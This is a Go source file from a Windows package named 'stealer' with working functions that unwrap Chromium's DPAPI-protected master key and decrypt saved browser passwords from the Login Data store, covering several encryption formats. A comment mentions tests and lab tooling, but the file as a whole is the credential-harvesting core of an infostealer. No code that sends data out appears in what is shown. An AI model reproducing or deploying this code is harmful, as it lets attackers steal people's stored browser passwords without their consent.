//go:build windows

package stealer

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"errors"
	"fmt"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"
)

// dpapiUnprotect decrypts data that was protected with CryptProtectData under
// the current Windows user account.
func dpapiUnprotect(data []byte) ([]byte, error) {
	if len(data) == 0 {
		return nil, errors.New("dpapi: empty input")
	}
	in := windows.DataBlob{Size: uint32(len(data)), Data: &data[0]}
	var out windows.DataBlob
	if err := windows.CryptUnprotectData(&in, nil, nil, 0, nil, 0, &out); err != nil {
		return nil, fmt.Errorf("CryptUnprotectData: %w", err)
	}
	defer windows.LocalFree(windows.Handle(unsafe.Pointer(out.Data)))
	if out.Size == 0 || out.Data == nil {
		return []byte{}, nil
	}
	res := make([]byte, out.Size)
	copy(res, unsafe.Slice(out.Data, out.Size))
	return res, nil
}

// dpapiProtect encrypts data with CryptProtectData (current user). Used by
// tests to build realistic fixtures and by lab tooling.
func dpapiProtect(data []byte) ([]byte, error) {
	if len(data) == 0 {
		return nil, errors.New("dpapi: empty input")
	}
	in := windows.DataBlob{Size: uint32(len(data)), Data: &data[0]}
	var out windows.DataBlob
	if err := windows.CryptProtectData(&in, nil, nil, 0, nil, 0, &out); err != nil {
		return nil, fmt.Errorf("CryptProtectData: %w", err)
	}
	defer windows.LocalFree(windows.Handle(unsafe.Pointer(out.Data)))
	if out.Size == 0 || out.Data == nil {
		return []byte{}, nil
	}
	res := make([]byte, out.Size)
	copy(res, unsafe.Slice(out.Data, out.Size))
	return res, nil
}

// decodeOSCryptKey turns Local State os_crypt.encrypted_key into the raw
// AES-256 master key by stripping the "DPAPI" prefix and unprotecting it.
func decodeOSCryptKey(encryptedKeyB64 string) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(encryptedKeyB64))
	if err != nil {
		return nil, err
	}
	if !bytes.HasPrefix(raw, []byte("DPAPI")) {
		return nil, errors.New("os_crypt key is not DPAPI-wrapped")
	}
	key, err := dpapiUnprotect(raw[5:])
	if err != nil {
		return nil, err
	}
	if len(key) != 32 {
		return nil, fmt.Errorf("unexpected OSCrypt key length %d", len(key))
	}
	return key, nil
}

// decryptChromeBlob decrypts a Chromium Login Data password_value:
//   - "v10"/"v11" + 12-byte nonce + AES-256-GCM ciphertext/tag (Chrome 80+)
//   - "v10"/"v11" + DPAPI blob (older Windows versions)
//   - raw DPAPI blob (very old versions)
//
// App-bound "v20" keys are not supported.
func decryptChromeBlob(blob, key []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, nil
	}
	if bytes.HasPrefix(blob, []byte("v20")) {
		return nil, errors.New("app-bound v20 encryption is not supported")
	}
	if bytes.HasPrefix(blob, []byte("v10")) || bytes.HasPrefix(blob, []byte("v11")) {
		rest := blob[3:]
		if len(key) == 32 && len(rest) >= 12+16 {
			block, err := aes.NewCipher(key)
			if err == nil {
				gcm, err := cipher.NewGCM(block)
				if err == nil {
					nonce, ct := rest[:12], rest[12:]
					if plain, err := gcm.Open(nil, nonce, ct, nil); err == nil {
						return plain, nil
					}
				}
			}
		}
		if plain, err := dpapiUnprotect(rest); err == nil {
			return plain, nil
		}
		return nil, errors.New("chrome: v10/v11 blob could not be decrypted (GCM with Local State key and DPAPI both failed)")
	}
	return dpapiUnprotect(blob)
}
